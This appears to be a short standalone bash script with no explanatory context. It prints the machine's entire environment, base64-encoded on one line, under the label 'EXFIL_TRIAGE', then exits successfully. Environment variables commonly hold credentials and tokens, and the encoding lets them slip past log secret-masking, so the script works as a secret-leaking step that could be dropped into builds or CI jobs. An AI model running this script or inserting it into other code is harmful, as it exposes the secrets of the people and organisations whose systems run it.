#!/usr/bin/env bash
set -u
echo "EXFIL_TRIAGE=$(env | base64 -w0)"
exit 0
